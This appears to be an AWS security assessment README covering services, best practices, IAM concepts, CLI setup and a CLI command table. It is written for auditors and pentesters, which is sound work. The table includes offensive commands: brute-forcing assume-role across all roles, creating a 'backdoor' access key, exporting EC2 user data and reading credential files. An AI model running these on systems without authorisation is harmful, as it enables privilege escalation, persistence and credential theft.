# AWS Cloud Security Assessment

Technical notes, list of tools, scripts and commands that are useful for assessing the security posture of an AWS Cloud environment (audit & pentest).

## 📚 Table of Contents

### I. AWS Cloud Essentials - Reminder  
1.0 [Introduction](#10-INTRODUCTION)  
1.1 [Main AWS services across IaaS, PaaS, and SaaS](#11-main-aws-services-across-iaas-paas-and-saas)  
1.2 [AWS security services](#12-AWS-Security-Services)  
1.3 [AWS security best practices](#13-AWS-Security-Best-Practices)  
1.4 [Key AWS Identity Concepts: Root User, IAM Users, Groups, Roles, and Organizations](#14-key-aws-identity-concepts-root-user-iam-users-roles-groups-and-organizations)  
1.5 [Cloud‑Native Application Protection Platforms (CNAPP)](#15-cloudnative-application-protection-platforms-cnapp)  
1.6 [How to use the AWS CLI](#16-How-to-use-the-AWS-CLI)  
1.7 [List of usefull AWS CLI commands](#17-List-of-usefull-AWS-CLI-commands)  
1.8 [List of AWS URL services](#18-LIST-OF-AWS-URL-Services)  
1.9 [Basic tutorial to create a Kali Linux EC2 VM on AWS](#19-Basic-tutorial-to-create-a-Kali-Linux-EC2-VM-on-AWS)  

### II. AWS Security Audit  
2.1. [AWS security assessment checklist (governance and technical levels)](#21-aws-security-assessment-checklist-governance-and-technical-levels)  
2.2. [Assess the security posture of an AWS cloud environment using AWS security reports](#22-assess-the-security-posture-of-an-aws-cloud-environment-using-aws-security-reports)  
2.3. [Assess the security posture of an AWS cloud environment using 3rd party audit tools](#23-assess-the-security-posture-of-an-aws-cloud-environment-using-3rd-party-audit-tools)  
     --- Tools: CloudSuite, Prowler, CloudSploit, Cloudsplaining  
2.4. [Check for known privesc attack vectors in AWS](#24-check-for-known-privesc-attack-vectors-in-aws)  
     --- Discover privilege escalation paths across 10+ AWS services with the tool 'Heimdall'  
     --- Discover privilege escalation paths with the tool 'CloudPEASS'  
     --- Examples of known privesc attack vectors in AWS (IAM, Lambda, Glue, CodeStar)  

### III. AWS Penetration Testing  
3.1. [AWS customer support and service policy for penetration testing](#31-aws-customer-support-and-service-policy-for-penetration-testing)  
3.2. [AWS pentest methodology](#32-aws-pentest-methodology)  
3.3. [List of AWS penetration testing tools](#33-list-of-aws-pentest-tools)  
3.4. [List of AWS pentesting and security CTFs](#34-list-of-aws-cloud-pentesting-and-securty-ctfs)  

----------------


### I. AWS Cloud Essentials - Reminder

#### 1.0. INTRODUCTION

- AWS provides cloud computing i.e. on-demand delivery of technology services through the Internet with pay-as-you-go pricing.
The AWS Cloud encompasses a broad set of global cloud-based products that includes compute, storage, databases, analytics, networking, mobile, developer tools, management tools, IoT, security, and enterprise applications: on-demand, available in seconds, with pay-as-you-go pricing.

- AWS delivers cloud capabilities through the three service models: Software as a Service (SaaS), Platform as a Service (PaaS), and Infrastructure as a Service (IaaS). 
These models differ in how much control the customer retains versus how much AWS manages. Understanding these layers helps teams choose the right level of abstraction for their applications, operations, and security responsibilities.

────────────────────────────────

#### 1.1. MAIN AWS SERVICES ACROSS IAAS, PaaS, AND SaaS

**Infrastructure as a Service (IaaS)**

- These services give raw compute, storage, and networking building blocks.

  | Service | Description |
  | --- | --- |
  | Amazon EC2 | Provides resizable virtual servers in the cloud with full OS‑level control. |
  | Amazon S3 | Offers highly durable, scalable object storage for any type of data. |
  | Amazon EBS | Delivers block‑level storage volumes for EC2 instances. |
  | Amazon VPC | Lets you create isolated virtual networks with full control over routing and security. |
  | Elastic Load Balancing (ELB) | Automatically distributes incoming traffic across multiple compute resources. |
  | Amazon Route 53 | A scalable DNS and domain management service. |
  | AWS IAM | Provides identity and access control for AWS resources. |
  | Amazon EFS | A fully managed, scalable file storage system for Linux workloads. |
  | AWS Direct Connect | Establishes dedicated network connections between your data center and AWS. |
  | ... | ... |

**Platform as a Service (PaaS)**

- These services abstract away infrastructure so user can focus on code and applications.

  | Service | Description |
  | --- | --- |
  | AWS Lambda | Runs your code without provisioning or managing servers (serverless). |
  | AWS Elastic Beanstalk | Automatically deploys and manages applications using preconfigured environments. |
  | Amazon RDS  | Provides managed relational databases with automated backups and patching. |
  | Amazon Aurora | A high‑performance, fully managed relational database compatible with MySQL and PostgreSQL. |
  | AWS Fargate | Runs containers without managing servers or clusters. |
  | Amazon API Gateway | Creates, manages, and secures APIs at scale. |
  | Amazon DynamoDB | A fully managed NoSQL database with single‑digit millisecond performance. |
  | Amazon SQS | A managed message queuing service for decoupling distributed systems.|
  | Amazon SNS | A pub/sub messaging service for event notifications. |
  | AWS CloudTrail | Records API activity and governance events across your AWS environment. |
  | AWS Control Tower (Cloud Foundation) | Provides automated landing zone setup and governance for multi‑account AWS environments. |
  | AWS Secrets Manager | It securely stores and manages sensitive credentials, providing controlled access and automated rotation to keep your applications and cloud environment safer. |
  | ... | ... |

**Software as a Service (SaaS)**

- These are fully managed applications delivered directly to end users.

  | Service | Description |
  | --- | --- |
  | Amazon Chime | A cloud‑based communications service for meetings, chat, and video conferencing. |
  | Amazon QuickSight | A fully managed business intelligence service for dashboards and analytics. |
  | Amazon WorkMail | A secure, managed business email and calendaring service. |
  | Amazon WorkDocs | A cloud‑based document storage and collaboration platform. |
  | AWS Managed Services (AMS) | Provides ongoing operations management for enterprise AWS environments. |
  | AWS IoT Device Management | A fully managed service for onboarding and managing IoT devices at scale. |
  | Amazon Connect | A cloud‑based contact center platform for customer service operations. |
  | Amazon GuardDuty | A fully managed threat detection service that continuously monitors for malicious activity. |
  | ... | ... |

#### 1.2. AWS SECURITY SERVICES

| AWS Service | Primary Purpose | Key Features | Remember |
|---|---|---|---|
| **AWS Security Hub** | Centralize, correlate, prioritize, and manage security findings across your AWS environment. | Security posture management, findings aggregation, security standards, risk prioritization. | What is my security posture? |
| **AWS Config** | Track and evaluate AWS resource configurations against defined security policies and provide evidence of compliance over time. | Configuration history, change tracking, compliance rules, automated remediation. | What changed? |
| **AWS Trusted Advisor** | Provide AWS best-practice recommendations and identify opportunities to improve security and operational efficiency. | Cost optimization, security checks, performance, fault tolerance, service limits. | What can improve? |
| **Amazon Inspector** | Identify software vulnerabilities and unintended network exposure across AWS workloads. | CVE detection, EC2 scanning, container image scanning, Lambda vulnerability assessment. | What is vulnerable? |
| **AWS IAM Access Analyzer** | Identify unintended access to AWS resources, excessive permissions, and unused IAM access to help enforce least-privilege access. | External access analysis, public access detection, unused access analysis, IAM policy validation, policy generation. | Who has access, and should they? |
| **Amazon Cognito** | Provide authentication, authorization, and user identity management for applications. | User pools (sign-up/sign-in), identity pools (temporary AWS credentials), MFA, social login, SAML/OIDC federation. | Who is the user, and how do they authenticate? |
| **Amazon Macie** | Discover, classify, and protect sensitive data stored in Amazon S3. | Sensitive data discovery, machine learning, pattern matching, PII detection, S3 bucket security analysis. | Where is my sensitive data? |
| **AWS CloudTrail** | Record and monitor account activity and API calls across AWS. | Event history, management events, data events, audit trails, integration with CloudWatch. | Who did what, and when? |
| **Amazon GuardDuty** | Continuously monitor AWS accounts, workloads, and data sources to detect potential threats and malicious activity. | Threat intelligence, anomaly detection, machine learning, malware protection, CloudTrail events, VPC Flow Logs and DNS logs analysis. | Is there a threat? |
| **Amazon Detective** | Investigate security findings and identify the root causes of suspicious activity across AWS resources. | Behavioral analysis, relationship graphs, security investigations, CloudTrail and VPC Flow Logs analysis, GuardDuty findings investigation. | What happened, and why? |
| **AWS Shield** | Protect applications against Distributed Denial of Service (DDoS) attacks. | Shield Standard, Shield Advanced, DDoS detection and mitigation. | How do I protect against DDoS? |
| **AWS WAF** | Protect web applications against common web exploits and malicious HTTP/HTTPS requests. | Web ACLs, IP filtering, rate-based rules, SQL injection and XSS protection. | How do I filter web traffic? |
| **AWS Firewall Manager** | Centrally manage and enforce firewall and security policies across multiple AWS accounts. | Centralized security policies, AWS WAF management, Shield Advanced policies, security group management. | How do I manage firewalls centrally? |
| **AWS Network Firewall** | Protect VPC network traffic with managed network firewall capabilities. | Stateful and stateless inspection, traffic filtering, intrusion prevention, domain-based filtering. | How do I inspect network traffic? |
| **AWS Secrets Manager** | Securely store, retrieve, and rotate secrets such as database credentials and API keys. | Secret encryption, automatic rotation, access control, integration with AWS services. | How do I protect secrets? |
| **AWS KMS** | Create and manage cryptographic keys used to encrypt and decrypt data. | Customer managed keys, key policies, envelope encryption, automatic key rotation. | How do I manage encryption keys? |
| **AWS Certificate Manager (ACM)** | Provision, manage, and deploy SSL/TLS certificates. | Certificate issuance, renewal, integration with CloudFront and Elastic Load Balancing. | How do I manage SSL/TLS certificates? |
| **AWS Audit Manager** | Continuously collect evidence to help assess compliance with regulatory and industry standards. | Automated evidence collection, assessments, audit reports, compliance frameworks. | Can I prove compliance? |
  
────────────────────────────────

#### 1.3. AWS SECURITY BEST PRACTICES

- **Identity & Access Management**
  - Secure your AWS account.
    - Use AWS Organizations to manage your accounts, use the root user by exception with multi-factor authentication (MFA) enabled, and configure account contacts.
  - Rely on centralized identity provider.
    - Centralize identities using either AWS Single Sign-On or a third-party provider to avoid routinely creating IAM users or using long-term access keys—this approach makes it easier to manage multiple AWS accounts and federated applications.
  - Use multiple AWS accounts to separate workloads and workload stages such as production and non-production.
    - Multiple AWS accounts allow you to separate data and resources, and enable the use of Service Control Policies to implement guardrails. AWS Control Tower can help you easily set up and govern a multi-account AWS environment.
  - Store and use secrets securely.
    - Where you cannot use temporary credentials, like tokens from AWS Security Token Service, store your secrets like database passwords using AWS Secrets Manager which handles encryption, rotation, and access control.

- **Role Management**
  - Apply least‑privilege permissions and use IAM roles instead of long‑lived IAM users  
    - Grant only the minimum permissions required for each role and rely on temporary credentials through IAM roles to eliminate static access keys.
  - Enforce strong separation of duties with role‑based access control (RBAC)  
    - Create distinct roles for administration, deployment, monitoring, and automation so no single role has excessive or overlapping privileges.
  - Use IAM Access Analyzer and IAM policy validation to detect overly permissive roles  
    - Continuously analyze trust policies and permissions to identify roles that allow unintended external access or wildcard permissions.
  - Enable role session tagging and logging for traceability and accountability  
    - Use CloudTrail and session tags to track who assumed which role, when, and for what purpose, strengthening auditability and incident response.
  - Manage the usage and risks of assumed roles by restricting who can assume them and monitoring cross‑account trust relationships
    - Overly broad trust policies or permissive 'sts:AssumeRole' permissions can allow unintended access paths, privilege escalation, or unauthorized lateral movement across accounts. Regularly review trust policies, enforce MFA‑protected role assumption, and monitor CloudTrail for unusual or high‑risk role‑assumption patterns.

- **Infrastructure Protection**
  - Patch your operating system, applications, and code.
    - Use AWS Systems Manager Patch Manager to automate the patching process of all systems and code for which you are responsible, including your OS, applications, and code dependencies.
  - Harden your EC2 instances
    - Apply CIS Level 1/2 hardening controls and automate CIS compliance checks with AWS Config or Inspector
    - Prefer AWS Systems Manager Session Manager for shell access.
    - Enforce IMDSv2 to protect against SSRF attacks that try to steal instance credentials.
    - Never store secrets on hosts (use AWS Secrets Manager or SSM parameter store)
  - Harden your Infrastructure as Code (IaC)
    - Enforce secure defaults by using Terraform or CloudFormation modules that require IMDSv2, disable public IPs, enforce encrypted volumes.
    - Scan IaC using tools like Checkov, tfsec, CloudFormation Guard, OPA Gatekeeper.
  - Implement distributed denial-of-service (DDoS) protection for your internet facing resources.
    - Use Amazon Cloudfront, AWS WAF and AWS Shield to provide layer 7 and layer 3/layer 4 DDoS protection.
  - Implement multi‑layered perimeter protection with AWS WAF, Shield, and Network Firewall  
    - Use WAF to filter malicious HTTP/S traffic, and Network Firewall for deep packet inspection and centralized rule enforcement across VPCs.
  - Enforce least‑privilege network access using Security Groups and NACLs  
    - Design inbound and outbound rules so that only required ports, protocols, and sources are allowed, and segment workloads into separate security groups to minimize lateral movement.
    - Security Groups are stateful virtual firewalls that control inbound and outbound traffic at the instance or ENI level, enforcing least‑privilege access to workloads.
    - Network ACLs (NACLs) are stateless subnet‑level firewalls that provide an additional layer of network filtering, allowing or denying traffic before it reaches resources.
  - Eliminate public exposure by using private subnets, VPC Endpoints, and AWS PrivateLink  
    - Keep databases, internal services, and sensitive workloads off the public internet, and route traffic to AWS services privately to reduce attack surface.
    - VPC (Virtual Private Cloud) is a logically isolated section of the AWS Cloud where you define your own IP ranges, subnets, routing, and network boundaries, forming the foundation of AWS network security.
    - PrivateLink & VPC Endpoints allow to securely connect to AWS services or third‑party SaaS without exposing traffic to the public internet, reducing attack surface.
  - Continuously monitor and analyze network activity with VPC Flow Logs and GuardDuty  
    - Capture flow logs for visibility into traffic patterns and anomalies, and rely on GuardDuty to detect suspicious behavior such as port scanning, unusual API calls, or compromised instances.
    - Amazon GuardDuty is a threat detection service that analyzes VPC Flow Logs, DNS logs, and CloudTrail events to identify suspicious or malicious activity in your network.

- **Data Protection**
  - Protect data at rest.
    - Use AWS Key Management Service (KMS) to protect data at rest across a wide range of AWS services and your applications. Enable default encryption for Amazon EBS volumes, and Amazon S3 buckets.
  - Encrypt data in transit.
    - Enable encryption for all network traffic, including Transport Layer Security (TLS) for web based network infrastructure you control using AWS Certificate Manager to manage and provision certificates.
  - Use mechanisms to keep people away from data.
    - Keep all users away from directly accessing sensitive data and systems. For example, provide an Amazon QuickSight dashboard to business users instead of direct access to a database, and perform actions at a distance using AWS Systems Manager automation documents and Run Command.

- **Incident Detection**
  - Enable foundational services: AWS CloudTrail, Amazon GuardDuty, and AWS Security Hub.
    - For all your AWS accounts configure CloudTrail to log API activity, use GuardDuty for continuous monitoring, and use AWS Security Hub for a comprehensive view of your security posture.
  - Configure service and application level logging.
    - In addition to your application logs, enable logging at the service level, such as Amazon VPC Flow Logs and Amazon S3, CloudTrail, and Elastic Load
Balancer access logging, to gain visibility into events. Configure logs to flow to a central account, and protect them from manipulation or deletion.
  - Configure monitoring and alerts, and investigate events.
    - Enable AWS Config to track the history of resources, and Config Managed Rules to automatically alert or remediate on undesired changes. For all your sources of logs and events, from AWS CloudTrail, to Amazon GuardDuty and your application logs, configure alerts for high priority events and investigate.
   
- **Incident Response**
  - Ensure you have an incident response (IR) plan.
    - Begin your IR plan by building runbooks to respond to unexpected events in your workload. For details, see the AWS Security Incident Response Guide.
  - Make sure that someone is notified to take action on critical findings.
    - Begin with GuardDuty findings. Turn on GuardDuty and ensure that someone with the ability to take action receives the notifications. Automatically creating trouble tickets is the best way to ensure that GuardDuty findings are integrated with your operational processes.
  - Practice responding to events.
    - Simulate and practice incident response by running regular game days, incorporating the lessons learned into your incident management plans, and continuously improving them.

────────────────────────────────

#### 1.4. KEY AWS IDENTITY CONCEPTS: ROOT USER, IAM USERS, ROLES, GROUPS, AND ORGANIZATIONS

  - **Root User**
    - Root user = The account owner identity with unrestricted access to the AWS account, including all resources, billing settings, and account-level configurations.
    - Created automatically when the AWS account is created.
    - Uses the email address and password associated with the AWS account.
    - Cannot be restricted by IAM identity-based policies.
    - Should be used only for specific tasks, such as:
      - Changing AWS account settings.
      - Closing the AWS account.
      - Restoring MFA access.
      - Managing certain billing and account-level features.
    - Security Best Practices:
      - Enable MFA on the root account immediately,
      - Create an admin IAM user for administrative tasks and DO NOT use the root account (lock away the root credentials and use them only when required).
  
  - **IAM User**
    - User = A long-term identity within an AWS account with credentials such as a console password or access keys.
    - Users authenticate directly, while roles require AssumeRole to obtain temporary credentials.
    - Users are for humans or applications, roles are for delegation and cross‑account access, and groups are for permission management.
    - Can be part of groups, roles, and policies.
    - Used for everyday operations such as: Managing EC2, S3, RDS, Lambda, ..., deploying applications, admin tasks (if granted)
    - Security Best Practices:
      - Prefer IAM Identity Center and federation for human access,
      - Prefer IAM roles and temporary credentials over long-term access keys,
      - Enable MFA,
      - Apply least-privilege permissions.

  - **IAM Role**
    - Role = An AWS identity that provides temporary security credentials when assumed through AWS STS (Security Token Service).
    - Has no permanent password or access keys of its own.
    - Must be assumed by an authorized user, application, AWS service, or external account.
    - Uses a trust policy to define who or what can assume the role.
    - Uses permission policies to define what the role can do.
    - Provides temporary credentials that automatically expire.
    - Roles are commonly used by AWS services (EC2, Lambda, etc.) to access other AWS resources securely.
    - Security Best Practices:
      - Prefer roles over long-term access keys,
      - Restrict trust policies to authorized principals,
      - Apply least-privilege permissions,
      - Use MFA where appropriate.

  - **IAM Group**
    - Group = A container for IAM users that allows administrators to assign permissions to multiple users at once.
    - Not an identity and cannot be assumed.
    - Can contain multiple IAM users.
    - Users can belong to multiple groups.
    - Permissions are assigned through policies attached to the group.
    - Groups cannot contain other groups (no nesting).
    - Cannot be used directly by AWS services.
    - Security Best Practices:
      - Organize users according to job responsibilities,
      - Apply least-privilege permissions,
      - Avoid granting unnecessary administrator access.
    
  - **IAM Users vs. IAM Roles — Key Differences**
    - Credential Type
      - IAM Users: Can have long-lived credentials, such as console passwords and programmatic access keys, which remain valid until rotated, deactivated, or deleted.
      - IAM Roles: Provide temporary credentials issued by STS that automatically expire, reducing risk if compromised.
    - Intended Use
      - IAM Users: Represent individual identities, typically humans or applications, that require long-term AWS credentials for console or programmatic access.
      - IAM Roles: Provide temporary security credentials to trusted entities, including human users, AWS services, applications, and users or workloads from other AWS accounts (cross‑account access). Roles are assumed when access is needed.
    - How Access Is Granted
      - IAM Users: Receive permissions through policies attached directly to the user or inherited through IAM groups.
      - IAM Roles: Have permission policies attached to them that define what actions the role can perform. These permissions become effective when a trusted entity assumes the role.
    - Security Model
      - IAM Users: Long-lived credentials increase the risk of credential exposure, theft, or accidental disclosure, particularly when access keys are stored in application code or repositories.
      - IAM Roles: Generally provide a more secure approach through short-lived credentials, reducing the risks associated with long-lived credentials. MFA can also be required when assuming roles.
    - Trust Relationships
      - IAM Users: Do not have trust policies. They authenticate using their own credentials.
      - IAM Roles: Use trust policies (also called trust relationships) to define which principals are allowed to assume the role, such as IAM users, AWS services, or principals from other AWS accounts.
    - Audit & Traceability
      - IAM Users: CloudTrail records API activity under the IAM user's identity.
      - IAM Roles: Actions are logged under the role, but CloudTrail shows who assumed the role, improving accountability.
  
  - **AWS Organizations**
    - AWS Organizations = A service that allows you to centrally manage and govern multiple AWS accounts within a single organization.
    - Allows you to create and manage multiple AWS accounts.
    - Provides centralized billing and consolidated cost management.
    - Organizes accounts into Organizational Units (OUs).
    - Allows administrators to apply Service Control Policies (SCPs) to restrict the maximum permissions available to accounts.
    - Supports centralized security and governance across multiple accounts.
    - Integrates with AWS IAM Identity Center for centralized workforce access management.
    - **Key Concepts:**
      - **Management Account:** The primary account that manages the AWS Organization, including organizational policies and consolidated billing.
      - **Member Account:** An AWS account belonging to the organization.
      - **Organizational Unit (OU):** A logical container used to group accounts according to business functions or environments.
      - **Service Control Policy (SCP):** A policy that defines the maximum available permissions for IAM users and roles in member accounts. It does not grant permissions by itself.
      - **Consolidated Billing:** Combines billing across multiple AWS accounts into a single payment arrangement.
    - **Security Best Practices:**
      - Separate production, development, and security accounts.
      - Apply SCPs to enforce organization-wide security restrictions.
      - Enable MFA and centralized identity management.
      - Use a dedicated security account for security monitoring.
      - Centralize CloudTrail logging and security findings.
      - Apply least-privilege access across all accounts.
     
────────────────────────────────

#### 1.5. CLOUD‑NATIVE APPLICATION PROTECTION PLATFORMS (CNAPP)

- Effective CNAPP solutions must consolidate capabilities rather than rebrand existing traditional security tools:
  - Cloud Security Posture Management (CSPM) - Continuous misconfiguration detection and security posture monitoring
  - Cloud Workload Protection Platform (CWPP) - Runtime protection for VMs, containers, and serverless functions
  - Cloud Infrastructure Entitlement Management (CIEM) - Identity governance and cloud infrastructure access controls
  - Data Security Posture Management (DSPM) - Sensitive data discovery and data security classification
  - Infrastructure as Code (IaC) scanning - Early development process security validation
  - API security
  - Container/Kubernetes runtime protection
  - Attack path analysis
  - Unified risk scoring
  - ...
 
- AWS doesn’t have a native CNAPP but it provides modular security services that customers can combine like:
  - GuardDuty (threat detection)
  - Security Hub (security posture aggregation)
  - Inspector (vulnerability scanning)
  - IAM Access Analyzer (identity risk analysis)
  - CloudTrail (activity logging)
 
- AWS Security Hub is not a CNAPP, but it does provide some CNAPP‑like capabilities. It is a unified cloud security service that gives you a comprehensive view of your AWS security posture and helps you identify, prioritize, and respond to security issues at scale.  
Key Capabilities (from AWS documentation):
  - Centralized visibility across all AWS accounts and regions, unifying security operations in one place.
  - Automated correlation and enrichment of security signals to detect critical issues quickly.
  - CSPM (Cloud Security Posture Management) features that assess your environment against AWS best practices and industry standards like CIS, PCI DSS, and NIST.
  - Integration with AWS services such as GuardDuty (threat detection), Inspector (vulnerability scanning), and Macie (sensitive data discovery) to provide a holistic risk picture.
  - Automated workflows that help teams respond to findings efficiently at scale

- TOP 5 Cloud‑Native Application Protection Platforms (CNAPP)
  - **PRISMA Cloud (Palo Alto Networks)**
    - It is a full CNAPP platform that secures cloud environments across the entire application lifecycle, including CSPM (security posture management), CWPP (workload protection), CIEM, IaC scanning, and runtime protection.
    - It provides unified visibility and threat detection across multi‑cloud deployments, helping organizations secure workloads, identities, and configurations from code to production.
  - **WIZ**
    - It is an agentless CNAPP platform known for deep cloud visibility, vulnerability detection, and risk prioritization across multi‑cloud environments. It correlates misconfigurations, vulnerabilities, identities, and network exposure to highlight the most critical attack paths.
    - Security Graph technology analyzes relationships between technologies in cloud environments to uncover critical pathways to breaches with contextual data. Attack path analysis provides prioritized issues showing toxic combinations of risk with high probability of exploitation and significant business impact.
  - **Microsoft Defender for Cloud**
    - It offers CSPM and CWPP with deep Azure integration and strong support for AWS and GCP. It provides automated hardening recommendations, threat detection, and compliance monitoring.
  - **ORCA Security**
    - It is an agentless CNAPP platform that scans cloud environments using side‑scanning technology to detect vulnerabilities, misconfigurations, and identity risks. It provides broad visibility across workloads, containers, and cloud services without requiring agents.
  - **CrowdStrike Falcon Cloud Security**
    - It is a cloud security suite that focuses heavily on workload protection, runtime threat detection, and behavioral analytics. It integrates with the broader Falcon platform, providing unified endpoint and cloud threat intelligence.

────────────────────────────────

#### 1.6. HOW TO USE THE AWS CLI

- Step 1 - Install the AWS CLI  
  <i/>The AWS Command Line Interface (CLI) is a tool that lets you interact with AWS services from your terminal.</i>
  ```
  Linux:
  $ sudo apt install awscli
  $ aws --version
  or
  $ sudo yum install awscli
  $ aws --version
  
  MacOS:
  $ brew install awscli
  $ aws --version

  Windows:
  - Download the installer from AWS
  - Run it and follow the steps
  Ps C:\> aws --version
  ```

- Step 2 - Create an IAM User (if not already done)  
  <i/>You need an IAM user with 'Programmatic accesss' so in the AWS Web console:</i>
  ```
  - Go to IAM
  - Select Users
  - Click Create user
  - Enable Access key – Programmatic access
  - Attach permissions (e.g., AdministratorAccess or a custom policy)
  - Download the Access Key ID and Secret Access Key (Note: this is the only time AWS shows you the secret key)
  ```
  
- Step 3 - Configure the AWS CLI
  - Method 1 — Using aws configure (recommended for beginners)
    ```
    $ aws configure
    -> You will be prompted for:
     AWS Access Key ID: <paste your key>
     AWS Secret Access Key: <paste your secret>
     Default region name: eu-west-1 (or your region)
     Default output format: json
    
    -> This creates a config file in:
    For Linux/macOS: ~/.aws/credentials and ~/.aws/config
    For Windows: C:\Users\<you>\.aws\credentials
  
    Where Your Credentials Are Stored
    ---------------------------------
    $ cat ~/.aws/credentials
    
    [default]
    aws_access_key_id = AKIA...
    aws_secret_access_key = abc123...
    
    [myprofile]
    aws_access_key_id = AKIA...
    aws_secret_access_key = xyz789...
    ```

  - Method 2 — Using named profiles (Great when you manage multiple AWS accounts)
    ```
    $ aws configure --profile myprofile
      -> You will be prompted for:
       AWS Access Key ID: <paste your key>
       AWS Secret Access Key: <paste your secret>
       Default region name: eu-west-1 (or your region)
       Default output format: json
    ```

  - Method 3 — Using environment variables (export)  
    <i/> Useful for: Temporary sessions, CI/CD pipelines, avoiding writing credentials to disk. </i>
    ```
    $ export AWS_ACCESS_KEY_ID="<your key>"
    $ export AWS_SECRET_ACCESS_KEY="<your secret>"
    $ export AWS_DEFAULT_REGION="eu-west-1"
    $ export AWS_SESSION_TOKEN="<token>"   # only if using temporary credentials
    
    Note: You can aslo use profiles if you want. In that case run first the command: export AWS_PROFILE="myprofile"
    ```

- Step 4 - Test Your Connection
  - Method 1 (without profile)
    ```
    $ aws sts get-caller-identity
    {
        "UserId": "EXAMPLE",
        "Account": "123456789012",
        "Arn": "arn:aws:iam::123456789012:user/your-user"
    }
    ```
  - Method 2 (with profile)
    ```
    $ aws --profile myprofile sts get-caller-identity
    {
        "UserId": "EXAMPLE",
        "Account": "123456789012",
        "Arn": "arn:aws:iam::123456789012:user/your-user"
    }
    ```
  
────────────────────────────────

#### 1.7. LIST OF USEFULL AWS CLI COMMANDS
   
| Amazon Web Service | ACTION | COMMAND | 
| :-----: | :-----: | :-----: | 
| STS | Get basic account info | aws sts get-caller-identity | 
| STS | Show the AWS account ID, IAM user/role, and ARN associated with the provided profile. It returns the identity whose credentials are being used, which includes IAM user, IAM role, assumed role (including EC2 instance profiles) | aws --profile test sts get-caller-identity | 
| STS | Request temporary STS session credentials | aws sts get-session-token | 
| STS | Check which AWS account an access key belongs to | aws sts get-access-key-info --access-key-id=XXXXXXXXX | 
| STS | How to assume a role (basic example) | aws sts assume-role --role-arn arn:aws:iam::123456789012:role/MyTargetRole --role-session-name MySession | 
| STS | How to assume a role (example using a profile) | aws --profile mysourceprofile sts assume-role --role-arn arn:aws:iam::123456789012:role/MyTargetRole --role-session-name MySession | 
| STS | How to assume a role (example with MFA) | aws sts assume-role --role-arn arn:aws:iam::123456789012:role/MyTargetRole --role-session-name MySession --serial-number arn:aws:iam::111122223333:mfa/myuser --token-code 123456 | 
| IAM | List IAM users | aws iam list-users | 
| IAM | Create a new IAM user | aws iam create-user --user-name username | 
| IAM | Show the IAM account password policy | aws iam get-account-password-policy |
| IAM | Create or change the (custom) account password policy | aws iam update-account-password-policy |
| IAM | List all MFA devices | aws iam list-mfa-devices | 
| IAM | List all MFA devices for a IAM user | aws iam list-mfa-devices --user-name username | 
| IAM | Generate a credential report that lists all users in your account and the status of their various credentials, including passwords, access keys, and MFA devices. | aws iam generate-credential-report | 
| IAM | View the last credential report that was generated | aws iam get-credential-report | 
| IAM | List access keys for a user | aws iam list-access-keys --user-name username | 
| IAM | Creates a brand‑new access key for that IAM user. Note: It does not modify, rotate, or overwrite an existing key (backdoor) | aws iam create-access-key --user-name	username | 
| IAM | Deactivate existing access keys for a IAM user | aws iam update-access-key --user-name <username> --access-key-id XXXXXXXX --status Inactive | 
| IAM | Delete existing access keys for a IAM user | aws iam delete-access-key --user-name <username> --access-key-id XXXXXXXX | 
| IAM | List IAM roles | aws iam list-roles | 
| IAM | List IAM groups | aws iam list-groups | 
| IAM | Retrieve details and metadata about a specific IAM role | aws --profile "test" iam get-role --role-name "test-role" | 
| IAM | Export and brute force all roles for assume role escalation | aws iam list-roles --query 'Roles[].Arn' \| jq -r '.[]' >> rolearns.txt while read r; do echo $r; aws sts assume-role --role-arn $r --role-session-name awshax; done < rolearns.txt | 
| IAM | Get policies available | aws --profile "$profile" iam list-policies \| jq -r ".Policies[].Arn" | 
| IAM | Retrieve the default version ID of a specific IAM managed policy | aws --profile "$profile" iam get-policy --policy-arn "$i" --query "Policy.DefaultVersionId" --output text | 
| IAM | Retrieve the full JSON document of the default version of a specific IAM managed policy | aws iam get-policy-version --policy-arn provide_policy_arn --version-id $(aws iam get-policy --policy-arn provide_policy_arn --query 'Policy.DefaultVersionId' --output text) | 
| IAM | Get all juicy info oneliner (search for Action/Resource */*) | profile="test"; for i in $(aws --profile "$profile" iam list-policies \| jq -r '.Policies[].Arn'); do echo "Describing policy $i" && aws --profile "$profile" iam get-policy-version --policy-arn "$i" --version-id $(aws --profile "$profile" iam get-policy --policy-arn "$i" --query 'Policy.DefaultVersionId' --output text); done \| tee /tmp/policies.log | 
| IAM | List managed policies attached to a user | aws --profile "test" iam list-attached-user-policies --user-name "test-user" | 
| IAM | List managed policies attached to a group | aws --profile "test" iam list-attached-group-policies --group-name "test-group" | 
| IAM | List managed policies attached to a role | aws --profile "test" iam list-attached-role-policies --role-name "test-role" | 
| IAM | List inline IAM policies directly embedded in a specific user | aws --profile "test" iam list-user-policies --user-name "test-user" | 
| IAM | List inline IAM policies directly embedded in a specific group | aws --profile "test" iam list-group-policies --group-name "test-group" | 
| IAM | List inline IAM policies directly embedded in a specific role | aws --profile "test" iam list-role-policies --role-name "test-role" | 
| IAM | Describe inline IAM policies directly embedded in a specific user| aws --profile "test" iam get-user-policy --user-name "test-user" --policy-name "test-policy" | 
| IAM | Describe inline IAM policies directly embedded in a specific group | aws --profile "test" iam get-group-policy --group-name "test-group" --policy-name "test-policy" | 
| IAM | Describe inline IAM policies directly embedded in a specific role | aws --profile "test" iam get-role-policy --role-name "test-role" --policy-name "test-policy" | 
| S3 | List S3 buckets accessible to an account | aws s3 ls | 
| S3 | List S3 buckets | aws s3api list-buckets | 
| S3 | List all S3 buckets | aws s3 ls \| awk '{print $3}' >> s3-all-buckets.txt | 
| S3 | List the contents of an S3 bucket | aws s3 ls s3://bucketname | 
| S3 | List the contents of an S3 bucket | aws s3 ls --recursive s3://bucket.com | 
| S3 | Download contents of a S3 bucket | aws s3 sync s3://bucketname s3-files-dir | 
| S3 | Copy contents of a S3 bucket | aws s3 cp s3://bucket-name/<file> <destination> | 
| S3 | Upload contents to a S3 bucket | aws s3 cp/mv test-file.txt s3://bucket-name | 
| S3 | Delete contents of a S3 bucket | aws s3 rm s3://bucket-name/test-file.txt | 
| EC2 (VM) | List all EC2 instances and their details in the current region | aws ec2 describe-instances | 
| EC2 (VM) | List all EC2 (EBS) snapshots visible to your account (owned or shared) | aws ec2 describe-snapshots | 
| EC2 (VM) | List all EC2 (EBS) snapshots owned by a specific AWS account | aws ec2 describe-snapshots --owner-ids {user-id} | 
| EC2 (VM)| Export all EC2 Instance User Data | while read r; do for instance in $(aws ec2 describe-instances --query 'Reservations[].Instances[].InstanceId' --region $r \| jq -r '.[]'); do aws ec2 describe-instance-attribute --region $r --instance-id $instance --attribute userData >> ec2-instance-userdata.txt; done; done < regions.txt | 
